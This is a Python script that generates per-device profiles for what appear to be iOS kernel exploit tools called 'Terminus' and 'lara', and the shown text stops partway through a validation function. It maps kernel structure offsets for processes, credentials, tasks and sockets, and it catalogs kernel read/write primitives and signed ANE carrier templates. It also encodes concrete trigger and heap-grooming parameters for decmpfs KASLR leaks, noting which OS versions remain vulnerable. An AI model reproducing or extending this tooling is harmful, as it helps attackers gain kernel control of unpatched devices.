#!/usr/bin/env python3
"""Generate Terminus + lara profiles from data/offsets.db.

Outputs (under --out-dir, default profiles/):
  terminus/device_profiles/<machine_lower>-<build_lower>.json  Terminus schema 1
  terminus/target_profile_generated.m                          kProfiles[] entries
  terminus/entries/<id>.c                                      per-build entry
  lara/<id>.json                                               lara offsets JSON
  lara/offsets_<id>.m                                          per-build C block
  lara/offsets_generated.m                                     combined dispatch
  index.json                                                   manifest/completeness

Nothing is hardcoded here: every value comes from the SQLite database (which is
rebuilt from per-build JSON records + documented baseline reference offsets).
"""
from __future__ import annotations

import argparse
import datetime
import json
import os
import re
import sqlite3
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import signing
import device_hwx

CAPABILITY_NAMES = [
    "BootKCRead", "BootKCWrite", "UnalignedBufferIO", "ExactRelayRestore",
    "TransientZeroWrite", "ArbitraryMappedRead", "ArbitraryMappedWrite",
    "CrossQwordIO", "CrossPageIO", "NeighborPreserving", "NoTargetZero",
    "PersistentLifecycle",
]

# Sealed HWX template catalog: every family used by the generated profiles
# (17 from OffsetFinder2 pinned fc5e8ed resources) plus Terminus's
# read_h13_template (e7814d9 resources). Every profile signs the full catalog
# so consumers can verify template bytes/size before loading any carrier.
TEMPLATE_CATALOG = {
    "read_template": {"size": 65536, "sha256": "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24"},
    "read_h12_template": {"size": 65536, "sha256": "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b"},
    "read_h13_template": {"size": 65536, "sha256": "729e2cea6e95b2676c1d5c30de811eebe6846a95b49421a5ca2e503ca7009802"},
    "read_s4_template": {"size": 65536, "sha256": "33c2fa3e3ec07e7edb7c69f44db9980f0ce341d915b0d82d60f5d037522973a0"},
    "read_s5_template": {"size": 65536, "sha256": "ef3ebb89ef0c1b8b6cbd6abbe72ec41566f9999e97697b9d76639006173b27c5"},
    "read_s6_template": {"size": 65536, "sha256": "51f58675461f9581c129241d1a24dd031802d291e31c96b8470df7eb5407ba9a"},
    "read_s9_template": {"size": 65536, "sha256": "87ded250e2962d0ca0831c8c9eb0a189481e6522b9f509feba7fcc4625a0ad91"},
    "read_s10_template": {"size": 65536, "sha256": "de8938698eaa106637d8082fb6c2e120b5ebad855eec26caf56160d721c0eb7c"},
    "write_max_template": {"size": 81920, "sha256": "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280"},
    "write_exact6_template": {"size": 81920, "sha256": "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636"},
    "zero_template": {"size": 65536, "sha256": "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63"},
    "zero_h12_template": {"size": 65536, "sha256": "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc"},
    "zero_h18_template": {"size": 81920, "sha256": "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d"},
    "zero_s4_template": {"size": 65536, "sha256": "6c23e162d4ac06c92fb962f164aa2db35feaef1a6814e0fc3d024ea2a00fdb0a"},
    "zero_s5_template": {"size": 65536, "sha256": "6b0c943a9b5549ab0fc09b2e74ced549f70cb5cbee89050a6475ea4dada0c8fc"},
    "zero_s6_template": {"size": 65536, "sha256": "033b23a9b4f4d9cca3fd2621b0ffca87e0aa706f16e91f66a9d2d991206ff931"},
    "zero_s9_template": {"size": 65536, "sha256": "9c04e4cff00cd8635cbf1cb25544193eb613a52d53461d7d3206fe166ff65cfe"},
    "zero_s10_template": {"size": 65536, "sha256": "28d98dcf58375515988aa6e2bc721af5a4713a29507e1abfa4ad4bdb532ad2fd"},
}
TEMPLATE_CATALOG_SHA256 = signing.sha256_hex(signing.canonical_bytes(TEMPLATE_CATALOG))

# Per-subtype selected template plan (matches OffsetFinder2 template_plan):
# (read_template, zero_template, zero_map_count).
TEMPLATE_PLAN = {
    1: ("read_template", "zero_template", 1),
    3: ("read_h12_template", "zero_h12_template", 1),
    4: ("read_s4_template", "zero_s4_template", 1),
    5: ("read_s5_template", "zero_s5_template", 1),
    6: ("read_s6_template", "zero_s6_template", 1),
    7: ("read_template", "zero_template", 1),
    9: ("read_s9_template", "zero_s9_template", 1),
    10: ("read_s10_template", "zero_s10_template", 1),
    11: ("read_template", "zero_h18_template", 2),
}

# RemoteCall fields: profile key -> (source table, source key).
REMOTE_CALL_FIELDS = [
    ("thread_machine_flags", "extra", "thread_jop_flags"),
    ("thread_options", "lara", "off_thread_options"),
    ("thread_t_tro", "lara", "off_thread_t_tro"),
    ("thread_ro_tro_proc", "lara", "off_thread_ro_tro_proc"),
    ("thread_ro_tro_task", "lara", "off_thread_ro_tro_task"),
    ("thread_ro_tro_exc_actions", "extra", "thread_ro_tro_exc_actions"),
    ("thread_mach_exc_info_code", "lara", "off_thread_mach_exc_info_code"),
    ("thread_mach_exc_info_subcode", "extra", "thread_mach_exc_info_subcode"),
    ("thread_mach_exc_info_exception_type", "lara", "off_thread_mach_exc_info_exception_type"),
    ("thread_mach_exc_info_os_reason", "lara", "off_thread_mach_exc_info_os_reason"),
    ("thread_ast", "lara", "off_thread_ast"),
    ("thread_ctid", "lara", "off_thread_ctid"),
    ("thread_machine_CpuDatap", "extra", "thread_machine_CpuDatap"),
    ("thread_machine_contextdata", "lara", "off_thread_machine_contextdata"),
    ("thread_machine_kstackptr", "lara", "off_thread_machine_kstackptr"),
    ("thread_machine_upcb", "lara", "off_thread_machine_upcb"),
    ("thread_machine_jop_pid", "lara", "off_thread_machine_jop_pid"),
    ("thread_machine_rop_pid", "lara", "off_thread_machine_rop_pid"),
    ("thread_task_threads_next", "lara", "off_thread_task_threads_next"),
    ("thread_task_threads_prev", "extra", "thread_task_threads_prev"),
    ("thread_id", "extra", "thread_id"),
    ("thread_cthread_self", "extra", "thread_cthread_self"),
    ("thread_mutex_lck_mtx_s", "extra", "thread_mutex_lck_mtx_s"),
    ("task_exc_guard", "lara", "off_task_task_exc_guard"),
    ("task_itk_space", "lara", "off_task_itk_space"),
    ("task_map", "lara", "off_task_map"),
    ("task_proc_ro", "extra", "task_proc_ro"),
    ("task_size", "extra", "task_size"),
    ("proc_task_alloc", "extra", "proc_task_alloc"),
    ("cpu_pending_ast", "extra", "cpu_pending_ast"),
    ("vm_map_pmap", "extra", "vm_map_pmap"),
]

# (Terminus struct field, DB offset name, kind)
TERMINUS_FIELDS = [
    ("staticKernelBase", "static_kernel_base", "hex64"),
    ("imageSize", "image_size", "hex64"),
    ("traceRingBase", "trace_ring_base", "hex64"),
    ("traceRingCounter", "trace_ring_counter", "hex64"),
    ("scratchBase", "scratch_base", "hex64"),
    ("scratchSize", "scratch_size", "hex64"),
    ("textExecBase", "text_exec_base", "hex64"),
    ("textExecProbeSize", "text_exec_probe_size", "hex64"),
    ("hostVMInfo64ControlBase", "host_vm_info64_control_base", "hex64"),
    ("hostVMInfo64DataBase", "host_vm_info64_data_base", "hex64"),
    ("hostVMInfo64Size", "host_vm_info64_size", "hex"),
    ("bulkReadControlBase", "bulk_read_control_base", "hex64"),
    ("bulkReadDataBase", "bulk_read_data_base", "hex64"),
    ("bulkReadFlavor", "bulk_read_flavor", "dec"),
    ("bulkReadCount", "bulk_read_count", "dec"),
    ("bulkReadAckControlBase", "bulk_read_ack_control_base", "hex64"),
    ("bulkReadAckDataBase", "bulk_read_ack_data_base", "hex64"),
    ("bulkReadAckFlavor", "bulk_read_ack_flavor", "dec"),
    ("bulkReadAckCount", "bulk_read_ack_count", "dec"),
    ("readPostObjectLinkOffset", "read_post_object_link_offset", "hex"),
    ("readSinkLowPlane", "read_sink_low_plane", "dec"),
    ("readSinkHighPlane", "read_sink_high_plane", "dec"),
    ("hwxCPUSubtype", "hwx_cpusubtype", "dec"),
    ("readTemplate", "read_template", "str"),
    ("readTemplateSize", "read_template_size", "dec"),
    ("readTemplateSHA256", "read_template_sha256", "str"),
    ("writeTemplate", "write_template", "str"),
    ("writeTemplateSize", "write_template_size", "dec"),
    ("writeTemplateSHA256", "write_template_sha256", "str"),
    ("writeLowPlane", "write_low_plane", "dec"),
    ("writeHighPlane", "write_high_plane", "dec"),
    ("exactBindVectorOffset", "exact_bind_vector_offset", "hex"),
    ("exactWriteTemplate", "exact_write_template", "str"),
    ("exactWriteTemplateSize", "exact_write_template_size", "dec"),
    ("exactWriteTemplateSHA256", "exact_write_template_sha256", "str"),
    ("zeroTemplate", "zero_template", "str"),
    ("zeroTemplateSize", "zero_template_size", "dec"),
    ("zeroTemplateSHA256", "zero_template_sha256", "str"),
    ("zeroMapCount", "zero_map_count", "dec"),
]

TERMINUS_ADDRESS_KEYS = [
    "static_kernel_base", "image_size", "trace_ring_base", "trace_ring_counter",
    "scratch_base", "scratch_size", "text_exec_base", "text_exec_probe_size",
    "host_vm_info64_control_base", "host_vm_info64_data_base", "host_vm_info64_size",
    "bulk_read_control_base", "bulk_read_data_base",
    "bulk_read_ack_control_base", "bulk_read_ack_data_base",
]

# Fields consumed by PR #29's runtime target-profile / offsets_profile mapping
# in addition to the Terminus struct fields above. Presence is fail-closed at
# export and validation time (read_post_object_link_offset may legitimately be
# zero on builds whose read path uses the legacy pair).
PR29_RUNTIME_EXTRA_FIELDS = [
    "bulk_read_flavor", "bulk_read_count",
    "bulk_read_ack_flavor", "bulk_read_ack_count",
    "read_sink_high_plane", "write_high_plane",
    "host_stats_umull_site", "proc_task_alloc", "thread_ro_tro_exc_actions",
    "allproc", "kernproc", "rootvnode",
    "ane_helper", "ane_consumer", "ane_immediate_caller", "ane_frame_size",
    "vm_map_pmap", "task_proc_ro", "task_size",
    "thread_machine_CpuDatap", "thread_id", "thread_jop_flags",
    "thread_cthread_self", "thread_mach_exc_info_subcode",
    "read_template", "read_template_size", "read_template_sha256",
    "write_template", "write_template_size", "write_template_sha256",
    "exact_write_template", "exact_write_template_size", "exact_write_template_sha256",
    "zero_template", "zero_template_size", "zero_template_sha256",
]

# lara offsets.m 27.0 block variable -> DB offset name
LARA_VAR_TO_DB = {
    "off_thread_t_tro": "thread_t_tro",
    "off_thread_ro_tro_proc": "thread_ro_tro_proc",
    "off_thread_ro_tro_task": "thread_ro_tro_task",
    "off_thread_machine_upcb": "thread_machine_upcb",
    "off_thread_machine_contextdata": "thread_machine_contextdata",
    "off_thread_ctid": "thread_ctid",
    "off_thread_options": "thread_options",
    "off_thread_mutex_lck_mtx_data": "thread_mutex_lock_word",
    "off_thread_machine_kstackptr": "thread_machine_kstackptr",
    "off_thread_guard_exc_info_code": "thread_mach_exc_info_code",
    "off_thread_mach_exc_info_code": "thread_mach_exc_info_code",
    "off_thread_mach_exc_info_os_reason": "thread_mach_exc_info_os_reason",
    "off_thread_mach_exc_info_exception_type": "thread_mach_exc_info_exception_type",
    "off_thread_ast": "thread_ast",
    "off_thread_task_threads_next": "thread_task_threads_next",
    "off_thread_machine_jop_pid": "thread_machine_jop_pid",
    "off_thread_machine_rop_pid": "thread_machine_rop_pid",
    "off_proc_p_list_le_next": "proc_p_list_le_next",
    "off_proc_p_list_le_prev": "proc_p_list_le_prev",
    "off_proc_p_proc_ro": "proc_p_proc_ro",
    "off_proc_p_pid": "proc_p_pid",
    "off_proc_p_fd": "proc_p_fd",
    "off_proc_p_flag": "proc_p_flag",
    "off_proc_p_textvp": "proc_p_textvp",
    "off_proc_p_name": "proc_p_name",
    "off_proc_ro_pr_task": "proc_ro_pr_task",
    "off_proc_ro_p_ucred": "proc_ro_p_ucred",
    "off_ucred_cr_label": "ucred_cr_label",
    "off_task_itk_space": "task_itk_space",
    "off_task_threads_next": "task_threads_next",
    "off_task_task_exc_guard": "task_exc_guard",
    "off_task_map": "task_map",
    "off_ipc_space_is_table": "ipc_space_is_table",
    "off_ipc_entry_ie_object": "ipc_entry_ie_object",
    "off_ipc_port_ip_kobject": "ipc_port_ip_kobject",
    "off_arm_kernel_saved_state_sp": "arm_kernel_saved_state_sp",
    "off_vm_map_hdr": "vm_map_hdr",
    "off_vm_map_header_nentries": "vm_map_header_nentries",
    "off_vm_map_entry_links_next": "vm_map_entry_links_next",
    "off_vm_map_entry_vme_object_or_delta": "vm_map_entry_object_or_delta",
    "off_vm_map_entry_vme_alias": "vm_map_entry_alias",
    "off_vm_map_header_links_next": "vm_map_header_links_next",
    "off_vm_object_vo_un1_vou_size": "vm_object_vo_un1_vou_size",
    "off_vm_object_ref_count": "vm_object_ref_count",
    "off_vm_named_entry_backing_copy": "vm_named_entry_backing_copy",
    "off_vm_named_entry_size": "vm_named_entry_size",
    "off_label_l_perpolicy_amfi": "label_l_perpolicy_amfi",
    "off_label_l_perpolicy_sandbox": "label_l_perpolicy_sandbox",
    "sizeof_ipc_entry": "sizeof_ipc_entry",
    # 27.0 offsets.m also sets these lower-block vars (fd chain / vnode / namecache)
    "off_filedesc_fd_ofiles": "filedesc_fd_ofiles",
    "off_filedesc_fd_cdir": "filedesc_fd_cdir",
    "off_fileproc_fp_glob": "fileproc_fp_glob",
    "off_fileglob_fg_data": "fileglob_fg_data",
    "off_fileglob_fg_flag": "fileglob_fg_flag",
    "off_vnode_v_name": "vnode_v_name",
    "off_vnode_v_parent": "vnode_v_parent",
    "off_vnode_v_data": "vnode_v_data",
    "off_vnode_v_mount": "vnode_v_mount",
    "off_vnode_v_ncchildren_tqh_first": "vnode_v_ncchildren_tqh_first",
    "off_vnode_v_nclinks_lh_first": "vnode_v_nclinks_lh_first",
    "off_vnode_v_usecount": "vnode_v_usecount",
    "off_vnode_v_iocount": "vnode_v_iocount",
    "off_vnode_v_writecount": "vnode_v_writecount",
    "off_vnode_v_flag": "vnode_v_flag",
    "off_namecache_nc_vp": "namecache_nc_vp",
    "off_namecache_nc_dvp": "namecache_nc_dvp",
    "off_namecache_nc_name": "namecache_nc_name",
    "off_namecache_nc_child_tqe_next": "namecache_nc_child_tqe_next",
}

CARRIER_DB_NAMES = [
    "proc_p_fd", "proc_p_fd_ofiles", "filedesc_fd_ofiles", "filedesc_fd_cdir", "fd_ofiles",
    "fileproc_fp_glob", "fileglob_fg_data", "fileglob_fg_flag", "fileglob_socket",
    "socket_so_rcv", "socket_rcv_queue", "socket_sb_cc", "socket_sb_hiwat", "socket_sb_mbcnt",
    "socket_sb_mbmax", "socket_sb_ctl", "socket_sb_lowat", "socket_sb_mb", "socket_sb_mbtail",
    "socket_rcv_tail", "socket_sb_lastrecord", "socket_sb_so", "socket_sb_flags", "socket_rcv_flags",
    "socket_sb_idealsize",
    "mbuf_m_next", "mbuf_m_nextpkt", "mbuf_m_data", "mbuf_m_len", "mbuf_m_type", "mbuf_m_flags",
    "mbuf_m_ext_buf", "mbuf_m_ext_free", "mbuf_m_ext_size", "mbuf_m_ext_arg", "mbuf_m_ext_refflags",
    "socket_pid_hash_descriptor", "socket_aperture_count_pointer", "socket_aperture_table_pointer",
    "socket_debug", "ptov_enabled", "ptov_count_pointer", "ptov_table_pointer",
    "pmap_root_tte", "pmap_root_ttep",
]


def now_iso() -> str:
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def sanitize_id(machine: str, build: str) -> str:
    return f"{machine.lower()}-{build.lower()}"


def c_ident(machine: str, build: str) -> str:
    return re.sub(r"[^A-Za-z0-9_]", "_", f"{machine}_{build}".replace(",", "_"))


def parse_val(row) -> int | str:
    if row["value_int"] is not None:
        return row["value_int"]
    txt = row["value_text"]
    if isinstance(txt, str):
        try:
            return int(txt, 0)
        except Exception:
            return txt
    return txt


def load_db(db_path: Path):
    import db_io
    with db_io.open_sqlite(db_path) as dbp:
        conn = sqlite3.connect(str(dbp))
        conn.row_factory = sqlite3.Row
        builds = [dict(r) for r in conn.execute("SELECT * FROM builds ORDER BY device, build")]
        has_slide_pin = conn.execute(
            "SELECT 1 FROM sqlite_master WHERE type='table' AND name='slide_pin'"
        ).fetchone() is not None
        has_ane_template = conn.execute(
            "SELECT 1 FROM sqlite_master WHERE type='table' AND name='ane_template'"
        ).fetchone() is not None
        out = []
        for b in builds:
            offs = {}
            cats = {}
            evidences = {}
            provenances = {}
            for r in conn.execute("SELECT * FROM offsets WHERE device=? AND build=?", (b["device"], b["build"])):
                offs[r["name"]] = parse_val(r)
                cats[r["name"]] = r["category"]
                evidences[r["name"]] = r["evidence"]
                provenances[r["name"]] = r["provenance"]
            kexts = [dict(r) for r in conn.execute("SELECT * FROM kexts WHERE device=? AND build=?", (b["device"], b["build"]))]
            slide_pin = None
            if has_slide_pin:
                row = conn.execute("SELECT data FROM slide_pin WHERE device=? AND build=?", (b["device"], b["build"])).fetchone()
                if row is not None:
                    try:
                        slide_pin = json.loads(row["data"])
                    except Exception:
                        slide_pin = None
            ane_template = None
            if has_ane_template:
                row = conn.execute("SELECT data FROM ane_template WHERE device=? AND build=?", (b["device"], b["build"])).fetchone()
                if row is not None:
                    try:
                        ane_template = json.loads(row["data"])
                    except Exception:
                        ane_template = None
            out.append({"build": b, "offsets": offs, "categories": cats, "kexts": kexts,
                        "evidence": evidences, "provenance": provenances,
                        "slide_pin": slide_pin, "ane_template": ane_template})
        conn.close()
    return out


def find_ane_interface(kexts: list[dict]) -> str | None:
    for k in kexts:
        if re.fullmatch(r"com\.apple\.driver\.AppleH\d+ANEInterface", k.get("bundle_id") or ""):
            return k["bundle_id"]
    return None


def capability_names(offsets: dict) -> list[str]:
    if isinstance(offsets.get("capabilities_names"), str):
        return [x for x in offsets["capabilities_names"].split("|") if x]
    mask = offsets.get("capabilities")
    if isinstance(mask, int):
        return [n for i, n in enumerate(CAPABILITY_NAMES) if mask & (1 << i)]
    return []


def build_terminus(b: dict) -> tuple[dict, str, list[str]]:
    offs = b["offsets"]
    missing = []
    for _, dbname, _ in TERMINUS_FIELDS:
        if dbname not in offs:
            missing.append(dbname)
    if "capabilities" not in offs and "capabilities_names" not in offs:
        missing.append("capabilities")
    for k in TERMINUS_ADDRESS_KEYS:
        if k not in offs:
            missing.append(k)
    for k in PR29_RUNTIME_EXTRA_FIELDS:
        if k not in offs or offs.get(k) in (None, ""):
            missing.append(k)
    if missing:
        raise ValueError(f"{b['build']['device']} {b['build']['build']}: missing Terminus/PR29 fields {sorted(set(missing))}")
    dev = b["build"]["device"]
    bld = b["build"]["build"]
    ident = sanitize_id(dev, bld)
    ane = find_ane_interface(b["kexts"])
    addr_keys = {
        "static_kernel_base", "trace_ring_base", "trace_ring_counter", "scratch_base",
        "text_exec_base", "host_vm_info64_control_base", "host_vm_info64_data_base",
        "bulk_read_control_base", "bulk_read_data_base",
        "bulk_read_ack_control_base", "bulk_read_ack_data_base",
    }
    addresses = {}
    for k in TERMINUS_ADDRESS_KEYS:
        v = offs[k]
        if k in addr_keys and isinstance(v, int):
            addresses[k] = f"0x{v:016x}"
        elif isinstance(v, int):
            addresses[k] = f"0x{v:x}"
        else:
            addresses[k] = str(v)
    templates = []
    for slot, tname, tsize, tsha in (
        ("read", "read_template", "read_template_size", "read_template_sha256"),
        ("write", "write_template", "write_template_size", "write_template_sha256"),
        ("exact", "exact_write_template", "exact_write_template_size", "exact_write_template_sha256"),
        ("zero", "zero_template", "zero_template_size", "zero_template_sha256"),
    ):
        templates.append({"name": offs.get(tname), "size": offs.get(tsize), "sha256": offs.get(tsha)})
    carrier = {}
    for k in CARRIER_DB_NAMES:
        if k in offs:
            v = offs[k]
            carrier[k] = f"0x{v:016x}" if isinstance(v, int) and v > 0xFFFF else (f"0x{v:x}" if isinstance(v, int) else v)
    evidence = {
        "host_stats_signature": f"0x{offs['host_stats_umull_site']:016x}" if isinstance(offs.get("host_stats_umull_site"), int) else None,
        "host_stats_variant": offs.get("host_stats_variant"),
        "hwx_cpu_subtype": offs.get("hwx_cpusubtype"),
        "ane_planar_result_planes": [offs.get("read_sink_low_plane"), offs.get("read_sink_high_plane")],
        "write_max_sink_planes": [offs.get("write_low_plane"), offs.get("write_high_plane")],
        "ane_planar_helper": f"0x{offs['ane_helper']:016x}" if isinstance(offs.get("ane_helper"), int) else None,
        "ane_planar_immediate_caller": f"0x{offs['ane_immediate_caller']:016x}" if isinstance(offs.get("ane_immediate_caller"), int) else None,
        "ane_planar_consumer": f"0x{offs['ane_consumer']:016x}" if isinstance(offs.get("ane_consumer"), int) else None,
        "ane_planar_immediate_stack_frame_size": f"0x{offs['ane_frame_size']:x}" if isinstance(offs.get("ane_frame_size"), int) else None,
        "ane_read_post_object_link_offset": f"0x{offs['read_post_object_link_offset']:x}" if isinstance(offs.get("read_post_object_link_offset"), int) else None,
        "ane_read_envelope_link_offset": f"0x{offs['read_post_object_link_offset'] + 8:x}" if isinstance(offs.get("read_post_object_link_offset"), int) and offs["read_post_object_link_offset"] else "0x0",
        "exact_bind_vector_offset": f"0x{offs['exact_bind_vector_offset']:x}" if isinstance(offs.get("exact_bind_vector_offset"), int) else None,
        "capabilities": f"0x{offs['capabilities']:x}" if isinstance(offs.get("capabilities"), int) else None,
        "zero_map_count": offs.get("zero_map_count"),
        "templates": templates,
        "socket_carrier": carrier,
        "source": "data/offsets.db",
    }
    evidence = {k: v for k, v in evidence.items() if v is not None}
    profile = {
        "schema": 1,
        "status": "candidate",
        "machine": dev,
        "build": bld,
        "kernel_sha256": b["build"]["kernel_sha256"],
        "ane_interface": ane,
        "addresses": addresses,
        "evidence": evidence,
        "firmware": {"ipsw_url": b["build"].get("ipsw_url")},
        "templates": templates,
        "template_catalog": TEMPLATE_CATALOG,
        "template_catalog_sha256": TEMPLATE_CATALOG_SHA256,
        "templates_validated": False,
        "runtime_validated": False,
        "generated_from": "data/offsets.db",
        "generated_at": now_iso(),
    }
    # C initializer
    lines = []
    lines.append("    {")
    lines.append(f'        .identifier = "{ident}",')
    lines.append(f'        .machine = "{dev}",')
    lines.append(f'        .build = "{bld}",')
    caps = capability_names(offs)
    cap_expr = " |\n            ".join(f"KRWCapability{x}" for x in caps) if caps else "0"
    lines.append(f"        .capabilities = {cap_expr},")
    for field, dbname, kind in TERMINUS_FIELDS:
        v = offs[dbname]
        if kind == "str":
            lit = json.dumps(str(v))
        elif kind == "hex64":
            lit = f"0x{int(v):x}ULL"
        elif kind == "hex":
            lit = f"0x{int(v):x}"
        else:
            lit = str(int(v))
        lines.append(f"        .{field} = {lit},")
    lines.append("    },")
    return profile, "\n".join(lines) + "\n", []


WIDE_VA_BASE_RANGE = (0xFFFFFE0000000000, 0xFFFFFE8000000000)
CLASSIC_VA_BASE_RANGE = (0xFFFFFFF000000000, 0xFFFFFFFF00000000)
KERNEL_VA_RANGES = [
    [0xFFFFFF8000000000, 0xFFFFFFFF00000000],
    [0xFFFFFE0000000000, 0xFFFFFE8000000000],
]
U64_MASK = (1 << 64) - 1


def va_layout_for_base(base: int) -> dict:
    """Per-build kernel VA width and top-byte tag semantics."""
    if isinstance(base, int) and WIDE_VA_BASE_RANGE[0] <= base < WIDE_VA_BASE_RANGE[1]:
        bits, band, tagged = 42, "wide", True
    elif isinstance(base, int) and CLASSIC_VA_BASE_RANGE[0] <= base < CLASSIC_VA_BASE_RANGE[1]:
        bits, band, tagged = 39, "classic", False
    else:
        raise ValueError(f"static_kernel_base not in a known kernel VA band: {base!r}")
    va_mask = (1 << bits) - 1
    return {
        "schema": 1,
        "kind": "kernel_va_layout",
        "bits": bits,
        "active_band": band,
        "va_mask": va_mask,
        "sign_bit": 1 << (bits - 1),
        "sign_extend_mask": (~va_mask) & U64_MASK,
        "top_byte_tag": tagged,
        "tag_bits": 8,
        "tag_mask": 0xFF00000000000000,
        "tag_shift": 56,
        "preserve_tag": tagged,
        "canonical_top_byte": 0xFF,
        "kernel_va_ranges": KERNEL_VA_RANGES,
    }


def va_layout_summary(vl) -> dict | None:
    if not isinstance(vl, dict):
        return None
    return {
        "schema": vl.get("schema"),
        "kind": vl.get("kind"),
        "bits": vl.get("bits"),
        "active_band": vl.get("active_band"),
        "top_byte_tag": vl.get("top_byte_tag"),
        "preserve_tag": vl.get("preserve_tag"),
        "va_mask": vl.get("va_mask"),
        "sign_bit": vl.get("sign_bit"),
    }


def version_tuple(v: str) -> tuple[int, ...]:
    return tuple(int(x) for x in re.findall(r"\d+", str(v or "")))


def slide_leak_for_version(version: str) -> dict:
    """Per-OS decmpfs uninitialized-page leak availability/parameters.

    CVE-2026-132412 (ResourceFork short chunk, type 10) is fixed in iOS 27.2;
    the truncated LZFSE 'bvxn' block leak (type 11) is fixed in iOS 27.3.
    Terminus tests 27.0 through 27.2.1 with the LZFSE trigger; 27.3 has no
    known decmpfs leak and must use a cached/seeded slide.
    """
    vt = version_tuple(version)
    res_avail = bool(vt) and vt < (27, 2)
    lzfse_avail = bool(vt) and vt < (27, 3)
    preferred = "lzfse_bvxn" if lzfse_avail else ("resourcefork" if res_avail else "none")
    return {
        "schema": 1,
        "kind": "kaslr_decmpfs_leak",
        "os_version": str(version or ""),
        "preferred": preferred,
        "triggers": {
            "resourcefork": {
                "available": res_avail,
                "reason": ("CVE-2026-132412 live (fixed in iOS 27.2)" if res_avail
                           else "CVE-2026-132412 fixed in iOS 27.2"),
                "params": {
                    "decmpfs_magic": 0x636D7066,
                    "decmpfs_type": 10,
                    "chunk_size": 65536,
                    "nshort": 16,
                    "nfull": 16,
                    "hole_off": 16,
                    "file_size": 2097152,
                    "regions": 16,
                    "scan_hole_off": 16,
                    "scan_len": 65520,
                    "fresh_file_per_loop": True,
                },
            },
            "lzfse_bvxn": {
                "available": lzfse_avail,
                "reason": ("truncated LZFSE bvxn block live (fixed in iOS 27.3; Terminus 27.0-27.2.1)"
                           if lzfse_avail else "truncated LZFSE bvxn block fixed in iOS 27.3"),
                "params": {
                    "decmpfs_magic": 0x636D7066,
                    "decmpfs_type": 11,
                    "uncompressed_size": 65536,
                    "plain_len": 698,
                    "cut": 22,
                    "block_magic": "bvxn",
                    "max_miss": 64,
                    "kpage_off": 0,
                    "msync_invalidate": True,
                    "pread_size": 65536,
                    "scan": {
                        "frame_chain_min_links": 3,
                        "stack_page_size": 16384,
                        "dedupe_distinct_words": True,
                    },
                    "groom": {
                        "park_threads": 800,
                        "park_pool": 1900,
                        "stack_size": 16384,
                        "squeeze_chunk": 16777216,
                        "squeeze_margin": 402653184,
                        "stack_collect_tick_s": 5,
                    },
                },
            },
        },
    }


def slide_leak_summary(sl) -> dict | None:
    if not isinstance(sl, dict):
        return None
    tr = sl.get("triggers") or {}
    return {
        "schema": sl.get("schema"),
        "kind": sl.get("kind"),
        "os_version": sl.get("os_version"),
        "preferred": sl.get("preferred"),
        "resourcefork_available": (tr.get("resourcefork") or {}).get("available"),
        "lzfse_available": (tr.get("lzfse_bvxn") or {}).get("available"),
    }


def slide_pin_summary(sp) -> dict | None:
    if not isinstance(sp, dict):
        return None
    cands = sp.get("candidates")
    if not isinstance(cands, list):
        return None
    return {
        "schema": sp.get("schema"),
        "kind": sp.get("kind"),
        "candidate_count": len(cands),
        "candidates_sha256": signing.sha256_hex(signing.canonical_bytes(cands)),
    }


def ane_template_summary(at) -> dict | None:
    if not isinstance(at, dict):
        return None
    return {
        "schema": at.get("schema"),
        "kind": at.get("kind"),
        "store_offset": (at.get("store") or {}).get("offset"),
        "regs": at.get("regs"),
        "slots": at.get("slots"),
        "read_delta28": (at.get("read") or {}).get("delta28"),
    }


def ane_generation_from_kexts(kexts: list[dict]) -> str | None:
    bundle = find_ane_interface(kexts) or ""
    if "H11ANEInterface" in bundle:
        return "H11"
    if "H16ANEInterface" in bundle:
        return "H16"
    return None


def templates_for_offs(offs: dict) -> dict:
    selected = {}
    for slot in ("read", "write", "exact_write", "zero"):
        name = offs.get(f"{slot}_template")
        size = offs.get(f"{slot}_template_size")
        sha = offs.get(f"{slot}_template_sha256")
        if not isinstance(name, str) or name not in TEMPLATE_CATALOG:
            raise ValueError(f"unknown template family for {slot}: {name!r}")
        exp = TEMPLATE_CATALOG[name]
        if (size, sha) != (exp["size"], exp["sha256"]):
            raise ValueError(f"template {name} binding mismatch: got ({size}, {sha}), expected {exp}")
        selected[slot] = {"name": name, "size": size, "sha256": sha}
    return {"schema": 1, "catalog_sha256": TEMPLATE_CATALOG_SHA256, **selected,
            "families": TEMPLATE_CATALOG}


def remote_call_for(extra: dict, lara_offsets: dict) -> dict:
    out = {"schema": 1}
    for name, source, key in REMOTE_CALL_FIELDS:
        val = extra.get(key) if source == "extra" else lara_offsets.get(key)
        if isinstance(val, int) and not isinstance(val, bool) and val > 0:
            out[name] = val
    return out


def structural_invariant_errors(dev: str, bld: str, lman: dict, kexts: list[dict]) -> list[str]:
    """Terminus kernel_layout.c-style structural checks for signed profiles."""
    errs: list[str] = []
    ident = f"{dev}/{bld}"
    ex = lman.get("extra_db_offsets")
    lo = lman.get("lara_offsets")
    carrier = lman.get("carrier")
    relay = lman.get("read_relay")
    bulk = lman.get("bulk_read")
    remote = lman.get("remote_call")
    tpl = lman.get("templates")
    if not all(isinstance(x, dict) for x in (ex, lo, carrier, relay, bulk, remote, tpl)):
        return [f"{ident}: missing carrier/read_relay/bulk_read/remote_call/templates block"]
    base, size = carrier.get("static_kernel_base"), carrier.get("image_size")
    if not isinstance(base, int) or not isinstance(size, int) or size <= 0:
        errs.append(f"{ident}: static_kernel_base/image_size invalid")
        base, size = 0, 0

    def in_range(addr, length: int) -> bool:
        return (isinstance(addr, int) and base <= addr and addr + length <= base + size)

    # Terminus krw_kernel_layout_validate constants and relationships.
    if carrier.get("scratch_size") != 0x3000:
        errs.append(f"{ident}: scratch_size != 0x3000")
    if relay.get("host_vm_info64_size") != 0x1A0:
        errs.append(f"{ident}: host_vm_info64_size != 0x1a0")
    trace_base, trace_counter = carrier.get("trace_ring_base"), carrier.get("trace_ring_counter")
